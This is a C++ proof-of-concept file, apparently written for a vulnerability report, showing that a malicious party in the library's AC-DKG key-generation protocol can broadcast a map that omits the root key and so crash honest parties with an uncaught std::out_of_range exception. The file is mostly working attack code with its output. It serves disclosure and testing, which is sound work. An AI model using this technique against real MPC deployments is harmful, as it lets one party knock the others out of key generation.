// PoC (mechanism): uncaught std::out_of_range in AC-DKG.
//
// In coinbase::mpc::ecdsampc::dkg_ac (src/cbmpc/protocol/ec_dkg.cpp:394) an
// honest party evaluates:
//     ecc_point_t Qj = ac_pub_all._j.at(ac.root->name);
// on `ac_pub_all._j`, a party_map_t<ecc_point_t> (== std::map<std::string,
// ecc_point_t>) BROADCAST by (possibly malicious) party j. Before this line the
// code consumes only the map's VALUES (build Rs, open commitment, ZK-verify),
// never checking that ac.root->name is a key. A malicious quorum member can
// broadcast a well-formed map that simply omits that key; std::map::at then
// throws std::out_of_range. The in-scope public C++ API (coinbase::api::*) has
// no try/catch, so the exception escapes the documented error_t contract.
//
// This program reproduces the exact defective primitive on the REAL type and
// the REAL deserializer: it serializes an attacker map missing the key, the
// honest side deserializes it, and indexes it with .at(root_name).

#include <cstdio>
#include <exception>
#include <map>
#include <string>

#include <cbmpc/core/buf.h>
#include <cbmpc/internal/core/convert.h>
#include <cbmpc/internal/crypto/base_ecc.h>

using coinbase::buf_t;
using coinbase::crypto::bn_t;
using coinbase::crypto::ecc_point_t;
using coinbase::crypto::ecurve_t;

int main() {
  const ecurve_t curve = coinbase::crypto::curve_secp256k1;
  const auto& G = curve.generator();
  const std::string root_name = "root";  // == ac.root->name expected by honest party

  // --- attacker (malicious party j) side: build a valid map that OMITS root_name.
  std::map<std::string, ecc_point_t> malicious_map;
  malicious_map["leaf_A"] = bn_t(7) * G;   // valid, on-curve points
  malicious_map["leaf_B"] = bn_t(9) * G;   // but NO entry for "root"
  buf_t wire = coinbase::ser(malicious_map);
  printf("[*] attacker broadcast map keys = {leaf_A, leaf_B}; serialized %d bytes\n", (int)wire.size());

  // --- honest party side: deserialize with the real converter (no key validation).
  std::map<std::string, ecc_point_t> received;
  coinbase::error_t rv = coinbase::convert(received, wire);
  printf("[*] honest deser rv=%d, received %d entries, contains 'root'=%d\n", (int)rv, (int)received.size(),
         (int)(received.count(root_name)));

  // --- the exact operation from ec_dkg.cpp:394, with NO surrounding try/catch
  //     (mirroring the in-scope C++ API). We add a catch here only to OBSERVE
  //     and report the throw; in the real call path there is none -> std::terminate.
  printf("[*] executing ec_dkg.cpp:394 ->  ac_pub_all._j.at(\"%s\")\n", root_name.c_str());
  fflush(stdout);
  try {
    ecc_point_t Qj = received.at(root_name);
    (void)Qj;
    printf("[-] no throw (unexpected)\n");
    return 1;
  } catch (const std::out_of_range& e) {
    printf("[+] CONFIRMED: std::out_of_range thrown: \"%s\"\n", e.what());
    printf("[+] In coinbase::api::ecdsa_mp::dkg_ac (no try/catch) this terminates the honest process.\n");
    return 0;
  }
}
